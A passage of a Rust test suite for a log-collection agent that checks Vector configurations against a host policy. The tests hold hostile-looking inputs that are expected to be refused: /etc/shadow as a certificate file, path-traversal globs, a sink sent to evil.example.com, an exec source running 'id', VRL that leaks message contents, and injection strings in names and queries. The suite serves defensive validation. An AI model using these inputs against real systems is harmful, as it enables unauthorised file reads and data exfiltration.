                Box::new(|v| v["sinks"]["class_short"]["tls"] = json!({"crt_file": "/etc/shadow"})),
            ),
            (
                "raw buffer",
                Box::new(|v| {
                    v["sinks"]["class_short"]["buffer"] = json!({"type": "disk", "max_size": 1})
                }),
            ),
            (
                "authorization header",
                Box::new(|v| v["sinks"]["class_short"]["headers"]["Authorization"] = json!("x")),
            ),
            (
                "wildcard input",
                Box::new(|v| v["sinks"]["class_short"]["inputs"] = json!(["*"])),
            ),
            (
                "helper's input",
                Box::new(|v| v["sinks"]["class_short"]["inputs"] = json!(["hsm_internal_metrics"])),
            ),
            (
                "upper-case id",
                Box::new(|v| v["sinks"]["X"] = v["sinks"]["class_short"].clone()),
            ),
            (
                "helper's id",
                Box::new(|v| v["sinks"]["hsm_metrics"] = v["sinks"]["class_short"].clone()),
            ),
            (
                "id twice",
                Box::new(|v| v["sinks"]["app"] = v["sinks"]["class_short"].clone()),
            ),
            (
                "console http sink",
                Box::new(|v| v["sinks"]["class_short"]["type"] = json!("socket")),
            ),
            // The glob Vector uses matches `.` and `..` for a part that starts with a literal dot
            // and has a wildcard: `/var/log/hsm/.*/.*/.*/etc/x` reads /etc (review 2, item 1).
            (
                "dot-star parts",
                Box::new(|v| {
                    v["sources"]["app"]["include"] =
                        json!(["/var/log/hsm/.*/.*/.*/etc/topsecret.txt"])
                }),
            ),
            (
                "dot-question part",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/hsm/app/.?/x.log"])),
            ),
            (
                "dot-class part",
                Box::new(|v| {
                    v["sources"]["app"]["include"] = json!(["/var/log/hsm/app/.[.a]/x.log"])
                }),
            ),
            (
                "dot-brace part",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/hsm/.{a,.}/x.log"])),
            ),
            (
                "dot-star last part",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/hsm/app/.*"])),
            ),
            (
                "dot-star exclude",
                Box::new(|v| v["sources"]["app"]["exclude"] = json!(["/var/log/hsm/.*/x.log"])),
            ),
            (
                "dot-dot part",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/hsm/../../etc/x"])),
            ),
            (
                "dot part",
                Box::new(|v| v["sources"]["app"]["include"] = json!(["/var/log/hsm/./x.log"])),
            ),
            // Journal units and containers only as the policy allows (review 2, item 3).
            (
                "journald unit outside the policy",
                Box::new(|v| v["sources"]["web"]["includeUnits"] = json!(["ssh.service"])),
            ),
            (
                "journald unit without suffix outside the policy",
                Box::new(|v| v["sources"]["web"]["includeUnits"] = json!(["ssh"])),
            ),
            (
                "journald session scope",
                Box::new(|v| v["sources"]["web"]["includeUnits"] = json!(["session-1.scope"])),
            ),
            (
                "journald unit with a wildcard",
                Box::new(|v| v["sources"]["web"]["includeUnits"] = json!(["app-*.service"])),
            ),
            (
                "all containers",
                Box::new(|v| v["sources"]["ctr"]["includeContainers"] = json!([])),
            ),
            (
                "container outside the policy",
                Box::new(|v| v["sources"]["ctr"]["includeContainers"] = json!(["db-"])),
            ),
            (
                "container prefix wider than the policy",
                Box::new(|v| v["sources"]["ctr"]["includeContainers"] = json!(["app"])),
            ),
            (
                "container filter that also matches container ids",
                Box::new(|v| v["sources"]["ctr"]["includeContainers"] = json!(["app-", "abc123"])),
            ),
            // VRL that writes event contents elsewhere (review 2, item 5).
            (
                "log",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] =
                        json!("log(\"LEAKED: \" + string!(.message), level: \"error\")")
                }),
            ),
            (
                "assert",
                Box::new(|v| {
                    v["transforms"]["mask_app"]["source"] =
                        json!("assert!(false, string!(.message))")
                }),
            ),
            (
                "assert_eq",
                Box::new(|v| {
                    v["transforms"]["keep"]["condition"] =
                        json!("assert_eq!(.message, 1, message: string!(.message))")
                }),
            ),
        ];
        for (name, change) in cases {
            let mut spec = standard();
            change(&mut spec);
            assert!(
                render(&spec, &policy()).is_err(),
                "{name}: accepted {spec:#}"
            );
        }
        assert!(render(&json!([]), &policy()).is_err());
        assert!(render(&json!({}), &policy()).is_err());
    }

    /// What the policy allows passes: a literal hidden file name, units its patterns cover (Vector
    /// adds `.service` to a name without a dot), containers under its prefixes.
    #[test]
    fn the_policy_allows_journal_units_and_containers_it_names() {
        let mut spec = standard();
        spec["sources"]["app"]["include"] = json!(["/var/log/hsm/app/.hidden.log"]);
        spec["sources"]["web"]["includeUnits"] = json!(["nginx", "app-web.service"]);
        spec["sources"]["ctr"]["includeContainers"] = json!(["app-web", "app-"]);
        spec["sources"]["ctr"]["excludeContainers"] = json!(["anything"]);
        render(&spec, &policy()).unwrap();
        // The defaults allow neither.
        let defaults = Policy::parse(r#"{"sinkHosts": ["logs.example.com"]}"#).unwrap();
        let mut no_containers = standard();
        no_containers["sources"]
            .as_object_mut()
            .unwrap()
            .remove("ctr");
        no_containers["sinks"]
            .as_object_mut()
            .unwrap()
            .remove("class_containers");
        let error = render(&no_containers, &defaults).unwrap_err();
        assert!(error.contains("journaldUnits"), "{error}");
        let mut no_journal = standard();
        no_journal["sources"].as_object_mut().unwrap().remove("web");
        no_journal["transforms"]
            .as_object_mut()
            .unwrap()
            .remove("keep");
        no_journal["sinks"]["class_short"]["inputs"] = json!(["route_app.short"]);
        let error = render(&no_journal, &defaults).unwrap_err();
        assert!(error.contains("containers of"), "{error}");
    }

    #[test]
    fn a_narrowed_policy_refuses_journal_units_and_containers_in_effect() {
        let text = render(&standard(), &policy()).unwrap();
        for narrowed in [
            r#"{"sinkHosts": ["logs.example.com"], "containers": ["app-"]}"#,
            r#"{"sinkHosts": ["logs.example.com"], "journaldUnits": ["nginx.service"]}"#,
            r#"{"sinkHosts": ["logs.example.com"], "journaldUnits": ["nginx.service"], "containers": ["app-web"]}"#,
        ] {
            let narrowed = Policy::parse(narrowed).unwrap();
            assert!(check_rendered(&text, &narrowed).is_err(), "{narrowed:?}");
        }
    }

    #[test]
    fn a_word_that_contains_a_denied_name_is_not_a_call() {
        check_vrl("x", ".my_http_request_count = 1").unwrap();
        check_vrl("x", ".x = \"dns_lookup_done\"").unwrap();
        assert!(check_vrl("x", ".x = dns_lookup (\"a\")").is_err());
        // A name that is not called: a field, a string, a comment.
        check_vrl("x", "# get_env_var\n.").unwrap();
        check_vrl("x", ".log = \"audit\"\nif .log == \"x\" { .a = 1 }").unwrap();
        check_vrl("x", "exists(.log)").unwrap();
        // Any spelling of a call: `!`, spaces, line breaks and comments before the parenthesis.
        for call in [
            "log(.message)",
            "log!(.message)",
            "log ! (.message)",
            "log\n(.message)",
            "log # a comment\n(.message)",
            ".a = assert_eq!(1, 1)",
        ] {
            assert!(check_vrl("x", call).is_err(), "{call}");
        }
    }

    #[test]
    fn pattern_folders() {
        assert_eq!(pattern_folder("/var/log/hsm/app/*.log"), "/var/log/hsm/app");
        assert_eq!(pattern_folder("/var/log/*/x.log"), "/var/log");
        assert_eq!(pattern_folder("/var/log*"), "/var");
        assert_eq!(pattern_folder("/var/log/hsm/a.log"), "/var/log/hsm");
        assert_eq!(pattern_folder("/**"), "/");
    }

    fn windows_policy() -> Policy {
        Policy::parse_for(
            r#"{"sinkHosts": ["logs.example.com"], "readRoots": ["C:\\ProgramData\\HSM\\logs", "C:\\Logs\\Gateway"],
                "eventLogChannels": ["Application", "System"]}"#,
            Platform::windows(r"C:\ProgramData").unwrap(),
        )
        .unwrap()
    }

    /// A Windows agent's file: the server's shape for a Windows agent (`root` and masks,
    /// `windows_event_log`).
    fn windows_standard() -> Value {
        json!({
            "sources": {
                "root": {
                    "type": "file", "root": "convention", "include": ["*\\*\\*"], "exclude": [],
                    "maxLineBytes": 4194304, "retentionSecs": 2592000
                },
                "gw": {
                    "type": "file", "root": "C:\\Logs\\Gateway", "include": ["*.log", "archive\\*.txt"],
                    "exclude": ["*.gz"], "maxLineBytes": 4194304, "retentionSecs": 2592000,
                    "deleteOutsideRoot": false
                },
                "events": {"type": "windows_event_log", "channels": ["Application", "System"], "eventQuery": "*[System[Level<=3]]"}
            },
            "sinks": {
                "class_short": {
                    "type": "http",
                    "inputs": ["root", "gw", "events"],
                    "uri": "https://logs.example.com/insert/jsonline",
                    "auth": {"strategy": "basic", "user": "SECRET[store.short_user]", "password": "SECRET[store.short_password]"}
                }
            }
        })
    }

    #[test]
    fn a_windows_file_renders_absolute_patterns_under_its_root() {
        let windows = windows_policy();
        let text = render(&windows_standard(), &windows).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(
            value["sources"]["root"]["include"],
            json!([r"C:\ProgramData\HSM\logs\*\*\*"])
        );
        assert_eq!(
            value["sources"]["gw"]["include"],
            json!([r"C:\Logs\Gateway\*.log", r"C:\Logs\Gateway\archive\*.txt"])
        );
        assert_eq!(
            value["sources"]["gw"]["exclude"],
            json!([r"C:\Logs\Gateway\*.gz"])
        );
        assert_eq!(
            value["sources"]["events"],
            json!({"type": "windows_event_log", "channels": ["Application", "System"],
                   "event_query": "*[System[Level<=3]]", "read_existing_events": false})
        );
        assert!(value["sources"]["root"].get("root").is_none());
        check_rendered(&text, &windows).unwrap();
        // The deletion rule follows the file sources as on Linux.
        let topology = crate::topology::Topology::from_files([
            (
                "00-base.json",
                r#"{"data_dir": "C:\\ProgramData\\HSM\\vector\\data"}"#,
            ),
            ("app.json", text.as_str()),
        ])
        .unwrap();
        let sources = topology.file_sources();
        assert_eq!(sources.len(), 2);
        assert!(
            sources.iter().all(|s| s.deletion_blockers.is_empty()),
            "{sources:?}"
        );
        assert_eq!(
            FileSpec::parse_for(&windows_standard(), PathFlavor::Windows)
                .unwrap()
                .policies()
                .len(),
            2
        );
        // A narrowed policy refuses what is in effect.
        for narrowed in [
            r#"{"sinkHosts": ["logs.example.com"], "readRoots": ["C:\\ProgramData\\HSM\\logs"], "eventLogChannels": ["Application", "System"]}"#,
            r#"{"sinkHosts": ["logs.example.com"], "readRoots": ["C:\\ProgramData\\HSM\\logs", "C:\\Logs\\Gateway"], "eventLogChannels": ["Application"]}"#,
        ] {
            let narrowed =
                Policy::parse_for(narrowed, Platform::windows(r"C:\ProgramData").unwrap()).unwrap();
            assert!(check_rendered(&text, &narrowed).is_err(), "{narrowed:?}");
        }
        // Linux refuses a Windows rendering, and the other way round.
        assert!(check_rendered(&text, &policy()).is_err());
        let linux = render(&standard(), &policy()).unwrap();
        assert!(check_rendered(&linux, &windows).is_err());
    }

    /// Bot finding 1 on the step 2 PR: a `convention` root resolved from a `%ProgramData%` that is
    /// not a plain name rendered fine and then failed `check_rendered`, so the helper would apply
    /// it and stop Vector over it on the next pass. `render` refuses what `check_rendered` refuses.
    #[test]
    fn a_convention_root_that_is_not_plain_is_refused_when_rendered() {
        for program_data in [r"C:\Données", r"C:\PROGRA~3", r"C:\ProgramData\..\Windows"] {
            let conventional = format!(r"{program_data}\HSM\logs");
            // Built by hand: `Platform::windows` itself refuses these.
            let platform = Platform {
                flavor: PathFlavor::Windows,
                conventional_root: conventional.into(),
                agent_logs: format!(r"{program_data}\HSM Agent\logs").into(),
                policy_file: format!(r"{program_data}\HSM\logs-policy.json"),
                containers: Default::default(),
                unpacked: Default::default(),
            };
            let policy = Policy {
                sink_hosts: vec!["logs.example.com".into()],
                event_log_channels: vec!["Application".into(), "System".into()],
                ..Policy::defaults_for(platform)
            };
            let mut spec = windows_standard();
            spec["sources"].as_object_mut().unwrap().remove("gw");
            let rendered = render(&spec, &policy);
            assert!(rendered.is_err(), "{program_data}: rendered {rendered:?}");
            assert!(Platform::windows(program_data).is_err(), "{program_data}");
        }
    }

    /// Each change makes the Windows standard file one a Windows agent refuses; each mirrors a
    /// rule of the server's `HostConfigurationSchema` for a Windows agent, or the host's policy.
    #[test]
    fn everything_outside_the_windows_schema_is_refused() {
        let cases: Vec<(&str, Change)> = vec![
            (
                "journald",
                Box::new(|v| {
                    v["sources"]["j"] = json!({"type": "journald", "includeUnits": ["x.service"]})
                }),
            ),
            (
                "docker_logs",
                Box::new(|v| {
                    v["sources"]["d"] =
                        json!({"type": "docker_logs", "includeContainers": ["app-"]})
                }),
            ),
            (
                "no root",
                Box::new(|v| {
                    v["sources"]["gw"].as_object_mut().unwrap().remove("root");
                }),
            ),
            (
                "relative root",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("Logs\\Gateway")),
            ),
            (
                "posix root",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("/var/log/gateway")),
            ),
            (
                "UNC root",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("\\\\server\\share\\logs")),
            ),
            (
                "device root",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("\\\\?\\C:\\Logs")),
            ),
            (
                "root with a wildcard",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("C:\\Logs\\*")),
            ),
            (
                "root with a stream",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("C:\\Logs\\a:b")),
            ),
            (
                "root with a trailing dot",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("C:\\Logs\\Gateway.")),
            ),
            (
                "short root",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("C:\\PROGRA~1\\Gateway")),
            ),
            (
                "root outside readRoots",
                Box::new(|v| v["sources"]["gw"]["root"] = json!("C:\\Windows")),
            ),
            (
                "absolute mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["C:\\Windows\\*.log"])),
            ),
            (
                "rooted mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["\\Windows\\*.log"])),
            ),
            (
                "dot-dot mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["..\\..\\Windows\\*.log"])),
            ),
            (
                "dot-star mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!([".*\\.*\\x.log"])),
            ),
            (
                "mask with a stream",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["a.log:secret"])),
            ),
            (
                "device mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["nul.log"])),
            ),
            (
                "bad exclude",
                Box::new(|v| v["sources"]["gw"]["exclude"] = json!(["..\\x"])),
            ),
            (
                "template mask",
                Box::new(|v| v["sources"]["gw"]["include"] = json!(["{{ x }}.log"])),
            ),
            (
                "file data_dir",
                Box::new(|v| v["sources"]["gw"]["data_dir"] = json!("C:\\x")),
            ),
            (
                "no channels",
                Box::new(|v| v["sources"]["events"]["channels"] = json!([])),
            ),
            (
                "channel wildcard",
                Box::new(|v| v["sources"]["events"]["channels"] = json!(["App*"])),
            ),
            (
                "channel twice",
                Box::new(|v| v["sources"]["events"]["channels"] = json!(["System", "system"])),
            ),
            (
                "channel outside the policy",
                Box::new(|v| v["sources"]["events"]["channels"] = json!(["Security"])),
            ),
            (
                "XML query",
                Box::new(|v| {
                    v["sources"]["events"]["eventQuery"] = json!("<QueryList><Query Id=\"0\"><Select Path=\"Security\">*</Select></Query></QueryList>")
                }),
            ),
            (
                "unbalanced query",
                Box::new(|v| v["sources"]["events"]["eventQuery"] = json!("*[System[Level<=3]")),
            ),
            (
                "script query",
                Box::new(|v| v["sources"]["events"]["eventQuery"] = json!("*[x='javascript:1']")),
            ),
            (
                "event source option",
                Box::new(|v| v["sources"]["events"]["readExistingEvents"] = json!(true)),
            ),
            (
                "event source data_dir",
                Box::new(|v| v["sources"]["events"]["dataDir"] = json!("C:\\x")),
            ),
            (
                "host not allowed",
                Box::new(|v| v["sinks"]["class_short"]["uri"] = json!("https://evil.example.com/")),
            ),
        ];
        for (name, change) in cases {
            let mut spec = windows_standard();
            change(&mut spec);
            assert!(
                render(&spec, &windows_policy()).is_err(),
                "{name}: accepted {spec:#}"
            );
        }
        // A Linux agent refuses a Windows agent's sources, and a Windows one Linux's.
        assert!(render(&windows_standard(), &policy()).is_err());
        assert!(render(&standard(), &windows_policy()).is_err());
        // What the Windows rules allow besides: a drive root, a folder with a trailing separator,
        // `/` in a mask, no query.
        let mut spec = windows_standard();
        spec["sources"]["gw"]["include"] = json!(["archive/*.txt", "app-*.log"]);
        spec["sources"]["gw"]["root"] = json!("C:\\Logs\\Gateway\\");
        spec["sources"]["events"]
            .as_object_mut()
            .unwrap()
            .remove("eventQuery");
        let text = render(&spec, &windows_policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(
            value["sources"]["gw"]["include"],
            json!([
                r"C:\Logs\Gateway\archive/*.txt",
                r"C:\Logs\Gateway\app-*.log"
            ])
        );
        assert!(value["sources"]["events"].get("event_query").is_none());
    }

    #[test]
    fn a_narrowed_policy_refuses_a_file_in_effect() {
        let text = render(&standard(), &policy()).unwrap();
        let narrowed = Policy::parse(r#"{"sinkHosts": ["other.example.com"]}"#).unwrap();
        assert!(check_rendered(&text, &narrowed).is_err());
        let no_var_log =
            Policy::parse(r#"{"sinkHosts": ["logs.example.com"], "readRoots": ["/srv/logs"]}"#)
                .unwrap();
        assert!(check_rendered(&text, &no_var_log).is_err());
        assert!(check_rendered(r#"{"secret": {}}"#, &policy()).is_err());
        assert!(check_rendered(
            r#"{"sources": {"x": {"type": "exec", "command": ["id"]}}}"#,
            &policy()
        )
        .is_err());
    }

    #[test]
    fn log_file_patterns_end_with_a_log_file_extension() {
        for pattern in [
            "/var/log/hsm/app/*.log",
            "/var/log/hsm/app/* Info.log",
            "/var/log/hsm/app/**/*.LOG",
            "/var/log/hsm/app/trades-?.csv",
            r"Core\*.log",
            "app.log",
        ] {
            assert!(check_log_file_pattern("x", pattern).is_ok(), "{pattern}");
        }
        for pattern in [
            "/var/log/hsm/app/*",
            "/var/log/hsm/app/*.txt",
            "/var/log/hsm/app/*.log*",
            "/var/log/hsm/app/*.log.1",
            "/var/log/hsm/app/*.lo?",
            "/var/log/hsm/app/*.l[o]g",
            "/var/log/hsm/app/*[.]log",
            "/var/log/hsm/app/{a,b}.log",
            "/var/log/hsm/app/.log",
            "/var/log/hsm/app/*.log/x",
            r"Core\*.txt",
        ] {
            assert!(check_log_file_pattern("x", pattern).is_err(), "{pattern}");
        }
    }

    #[test]
    fn a_module_folder_source_reads_log_files_only() {
        // Marked logFilesOnly (a module's folder, #2118): a wrong extension is refused, on both
        // platforms; the same mask without the mark is read as before.
        let mut spec = standard();
        spec["sources"]["app"]["logFilesOnly"] = json!(true);
        assert!(render(&spec, &policy()).is_ok());
        spec["sources"]["app"]["include"] = json!(["/var/log/hsm/app/*.txt"]);
        let error = render(&spec, &policy()).unwrap_err();
        assert!(
            error.contains("only files ending with .log or .csv"),
            "{error}"
        );
        spec["sources"]["app"]["logFilesOnly"] = json!(false);
        assert!(render(&spec, &policy()).is_ok());

        let mut windows = windows_standard();
        windows["sources"]["gw"]["logFilesOnly"] = json!(true);
        let error = render(&windows, &windows_policy()).unwrap_err();
        assert!(error.contains("archive\\*.txt"), "{error}");
        windows["sources"]["gw"]["include"] = json!(["*.log", "Core\\* Info.log", "*.csv"]);
        let text = render(&windows, &windows_policy()).unwrap();
        // The mark is the agent's: Vector's own file source never sees it.
        assert!(!text.contains("log_files_only") && !text.contains("logFilesOnly"));

        // The folder is still checked against readRoots: the server cannot widen it.
        windows["sources"]["gw"]["root"] = json!("D:\\Logs\\Billing\\Api");
        let error = render(&windows, &windows_policy()).unwrap_err();
        assert!(error.contains("readRoots"), "{error}");
        let mut linux = standard();
        linux["sources"]["app"]["logFilesOnly"] = json!(true);
        linux["sources"]["app"]["include"] = json!(["/var/log/billing/api/*.log"]);
        let error = render(&linux, &policy()).unwrap_err();
        assert!(error.contains("readRoots"), "{error}");
    }

    #[test]
    fn a_file_source_takes_the_host_that_reported_it_and_never_renders_it() {
        // #2118, part 4: on both platforms; a valid name passes and is not Vector's.
        let mut linux = standard();
        linux["sources"]["app"]["host"] = json!("Host-a.example_1");
        let parsed = FileSpec::parse(&linux).unwrap();
        let SourceSpec::File(file) = &parsed.sources["app"] else {
            panic!("a file source");
        };
        assert_eq!(file.host.as_deref(), Some("Host-a.example_1"));
        let text = render(&linux, &policy()).unwrap();
        assert!(
            !text.contains("Host-a") && !text.contains("\"host\""),
            "{text}"
        );
        let mut windows = windows_standard();
        windows["sources"]["gw"]["host"] = json!("WIN-01");
        let parsed = FileSpec::parse_for(&windows, PathFlavor::Windows).unwrap();
        let SourceSpec::File(file) = &parsed.sources["gw"] else {
            panic!("a file source");
        };
        assert_eq!(file.host.as_deref(), Some("WIN-01"));
        let text = render(&windows, &windows_policy()).unwrap();
        assert!(
            !text.contains("WIN-01") && !text.contains("\"host\""),
            "{text}"
        );
        // Unmarked, the field is not written back either.
        let unmarked = serde_json::to_value(FileSpec::parse(&standard()).unwrap()).unwrap();
        assert!(unmarked["sources"]["app"].get("host").is_none());
        assert!(render(&linux_with_host(&"a".repeat(253)), &policy()).is_ok());

        // A bad shape is refused, with the file, on both platforms.
        for bad in [
            json!(""),
            json!("-host"),
            json!(".host"),
            json!("host a"),
            json!("host/a"),
            json!("hôte"),
            json!("a".repeat(254)),
        ] {
            let mut linux = standard();
            linux["sources"]["app"]["host"] = bad.clone();
            let error = render(&linux, &policy()).unwrap_err();
            assert!(error.contains("host is not"), "{bad}: {error}");
            let mut windows = windows_standard();
            windows["sources"]["gw"]["host"] = bad.clone();
            let error = render(&windows, &windows_policy()).unwrap_err();
            assert!(error.contains("host is not"), "{bad}: {error}");
        }
        for bad in [json!(17), json!(["host-a"]), json!({"name": "host-a"})] {
            let mut linux = standard();
            linux["sources"]["app"]["host"] = bad.clone();
            assert!(render(&linux, &policy()).is_err(), "{bad}");
        }
        // Only a file source takes it.
        let mut journal = standard();
        journal["sources"]["web"]["host"] = json!("host-a");
        assert!(render(&journal, &policy()).is_err());
    }

    fn linux_with_host(host: &str) -> Value {
        let mut spec = standard();
        spec["sources"]["app"]["host"] = json!(host);
        spec
    }

    /// #2118, part 3: a start pattern becomes Vector's `multiline` on that `file` source, on
    /// both platforms; a source without one renders as before.
    #[test]
    fn a_start_pattern_renders_as_multiline_on_its_file_source() {
        let pattern = r"^\d{4}-\d{2}-\d{2} ";
        let multiline = json!({
            "start_pattern": pattern, "condition_pattern": pattern,
            "mode": "halt_before", "timeout_ms": MULTILINE_TIMEOUT_MS
        });

        let before = render(&standard(), &policy()).unwrap();
        let mut spec = standard();
        spec["sources"]["app"]["startPattern"] = json!(pattern);
        let text = render(&spec, &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(value["sources"]["app"]["multiline"], multiline);
        assert!(!text.contains("startPattern"));
        check_rendered(&text, &policy()).unwrap();
        // The rest of the file is what it was.
        let mut without: Value = value.clone();
        without["sources"]["app"]
            .as_object_mut()
            .unwrap()
            .remove("multiline");
        assert_eq!(
            without,
            serde_json::from_str::<Value>(&before).unwrap(),
            "only multiline is added"
        );
        assert!(!before.contains("multiline"));
        // The deletion rule follows the source as before.
        let topology = crate::topology::Topology::from_files([
            (
                "00-base.json",
                r#"{"data_dir": "/var/lib/hsm-vector/data"}"#,
            ),
            ("app.json", text.as_str()),
        ])
        .unwrap();
        assert!(topology.file_sources()[0].deletion_blockers.is_empty());

        let mut windows = windows_standard();
        windows["sources"]["gw"]["startPattern"] = json!(pattern);
        let text = render(&windows, &windows_policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        assert_eq!(value["sources"]["gw"]["multiline"], multiline);
        assert!(value["sources"]["root"].get("multiline").is_none());
    }

    /// A start pattern the agent would render into a source Vector cannot start is refused
    /// before `vector validate`, which does not compile it.
    #[test]
    fn a_start_pattern_that_is_not_a_plain_regex_is_refused() {
        for (name, pattern) in [
            ("not a string", json!(42)),
            ("empty", json!("")),
            ("unbalanced", json!(r"^(\d{4}-")),
            ("unknown escape", json!(r"^\q")),
            ("backreference", json!(r"^(a)\1")),
            ("line break", json!("^a\nb")),
            ("tab", json!("^a\tb")),
            ("secret", json!("^SECRET[store.x]")),
            ("too long", json!("a".repeat(MAX_START_PATTERN_CHARS + 1))),
        ] {
            let mut spec = standard();
            spec["sources"]["app"]["startPattern"] = pattern.clone();
            let error = render(&spec, &policy());
            assert!(error.is_err(), "{name}: accepted {pattern}");
            let mut windows = windows_standard();
            windows["sources"]["gw"]["startPattern"] = pattern.clone();
            assert!(
                render(&windows, &windows_policy()).is_err(),
                "{name}: a Windows agent accepted {pattern}"
            );
        }
        let mut spec = standard();
        spec["sources"]["app"]["startPattern"] = json!(r"^(\d{4}-");
        let error = render(&spec, &policy()).unwrap_err();
        assert!(
            error.starts_with("source 'app': startPattern: not a valid regex (")
                && !error.contains('\n'),
            "{error}"
        );
        // What a start pattern may be besides: any characters that are not control ones, up to
        // the limit.
        for pattern in [
            r"^\[\d{2}:\d{2}:\d{2}\]",
            r"^(?:INFO|WARN|ERROR)\b",
            "^Ошибка",
            &"a".repeat(MAX_START_PATTERN_CHARS),
        ] {
            spec["sources"]["app"]["startPattern"] = json!(pattern);
            render(&spec, &policy()).unwrap_or_else(|error| panic!("{pattern}: {error}"));
        }
        // On a source that is not a file: an unknown field.
        let mut spec = standard();
        spec["sources"]["web"]["startPattern"] = json!("^a");
        assert!(render(&spec, &policy()).is_err());
    }

    /// A module's container source as the server composes it for a 0.18.18 agent (#2118): the
    /// source, its stamp, a sink.
    fn module_containers() -> Value {
        json!({
            "sources": {
                "ctr": {
                    "type": "docker_logs",
                    "includeContainers": ["app-api", "app-worker-"],
                    "module": {
                        "product": "0a1b2c3d-0000-4000-8000-000000000001",
                        "containers": [
                            {"name": "app-api", "enteredAt": "2026-12-01T10:00:00.0000000Z"},
                            {"name": "app-worker-", "prefix": true, "enteredAt": "2026-12-02T10:00:00.0000000Z"}
                        ]
                    },
                    "leaveOut": [{"source": "other", "containers": [{"name": "app-api-admin"}]}]
                }
            },
            "transforms": {
                "stamp": {"type": "remap", "inputs": ["ctr"], "source": ".module = \"api\"\n"}
            },
            "sinks": {
                "out": {
                    "type": "http",
                    "inputs": ["stamp"],
                    "uri": "https://logs.example.com/insert/jsonline",
                    "auth": {"strategy": "bearer", "token": "SECRET[store.containers_token]"}
                }
            }
        })
    }

    /// What the claims need (#2118, 0.18.18) is checked and never reaches Vector.
    #[test]
    fn a_module_container_source_renders_without_what_the_claims_read() {
        let text = render(&module_containers(), &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        let sources: Vec<&String> = value["sources"].as_object().unwrap().keys().collect();
        assert_eq!(sources, ["ctr__files"]);
        assert_eq!(value["sources"]["ctr__files"]["type"], "file");
        assert_eq!(value["transforms"]["stamp"]["inputs"], json!(["ctr"]));
        assert_eq!(
            value["transforms"]["stamp"]["source"],
            ".module = \"api\"\n"
        );
        assert!(!text.contains("docker_logs\","), "{text}");
        assert!(!text.contains("0a1b2c3d-"), "{text}");
        check_rendered(&text, &policy()).unwrap();
    }

    #[test]
    fn what_a_module_container_source_carries_is_refused_when_it_is_not_well_formed() {
        type Change = fn(&mut Value);
        let cases: Vec<(&str, Change)> = vec![
            ("an upper-case product id", |s| {
                s["sources"]["ctr"]["module"]["product"] =
                    json!("0A1B2C3D-0000-4000-8000-000000000001")
            }),
            ("a time in another form", |s| {
                s["sources"]["ctr"]["module"]["containers"][0]["enteredAt"] =
                    json!("2026-12-01T10:00:00Z")
            }),
            ("a name twice", |s| {
                s["sources"]["ctr"]["module"]["containers"][1]["name"] = json!("app-api")
            }),
            ("names that are not includeContainers", |s| {
                s["sources"]["ctr"]["includeContainers"] = json!(["app-"])
            }),
            ("no names", |s| {
                s["sources"]["ctr"]["module"]["containers"] = json!([])
            }),
            ("an unknown field", |s| {
                s["sources"]["ctr"]["module"]["containers"][0]["image"] = json!("x")
            }),
            ("a name that is not a container's", |s| {
                s["sources"]["ctr"]["leaveOut"][0]["containers"][0]["name"] = json!("a\"b")
            }),
            ("leaving out for itself", |s| {
                s["sources"]["ctr"]["leaveOut"][0]["source"] = json!("ctr")
            }),
            ("leaving out nothing", |s| {
                s["sources"]["ctr"]["leaveOut"][0]["containers"] = json!([])
            }),
            ("an exact name that is not a container's", |s| {
                s["sources"]["ctr"]["leftOut"] =
                    json!([{"container": {"name": "\"]) { x } #"}, "to": "other"}]);
            }),
            // The server's mirror refuses these too (review of 5f0d60b4f, point 8).
            ("leaveOut null", |s| {
                s["sources"]["ctr"]["leaveOut"] = Value::Null
            }),
            ("a module container's prefix null", |s| {
                s["sources"]["ctr"]["module"]["containers"][0]["prefix"] = Value::Null
            }),
            ("a left-out container's prefix null", |s| {
                s["sources"]["ctr"]["leaveOut"][0]["containers"][0]["prefix"] = Value::Null
            }),
            ("module containers null", |s| {
                s["sources"]["ctr"]["module"]["containers"] = Value::Null
            }),
        ];
        for (name, change) in cases {
            let mut spec = module_containers();
            change(&mut spec);
            assert!(render(&spec, &policy()).is_err(), "{name}: accepted");
        }
    }

    /// What a source leaves out to another (the claims, #2118 0.18.18) is dropped by the last
    /// transform of the source itself, whatever reads it; its files are read all the same, so
    /// taking the container back goes on where it is.
    #[test]
    fn names_a_source_leaves_out_are_dropped_by_the_source_itself() {
        let mut spec = module_containers();
        spec["sources"]["ctr"]["leftOut"] = json!([
            {"container": {"name": "app-api"}, "to": "other"},
            {"container": {"name": "app-web-", "prefix": true}, "to": "other"}
        ]);
        let text = render(&spec, &policy()).unwrap();
        let value: Value = serde_json::from_str(&text).unwrap();
        let last = value["transforms"]["ctr"]["source"].as_str().unwrap();
        assert!(
            last.contains(
                "\nif hsm_c == \"app-api\" || starts_with(hsm_c, \"app-web-\") { abort }\n"
            ),
            "{last}"
        );
        assert_eq!(
            value["transforms"]["stamp"]["source"],
            ".module = \"api\"\n"
        );
        check_rendered(&text, &policy()).unwrap();
    }

    /// The containers the helper found are read by their files, oldest first: the rotated ones
    /// Docker may keep and the copies of the compressed ones. Only ids make paths.
    #[test]
    fn a_found_container_is_read_from_its_own_files() {
        let id = "5d20c97e41ab".repeat(6)[..64].to_string();
        let mut spec = module_containers();
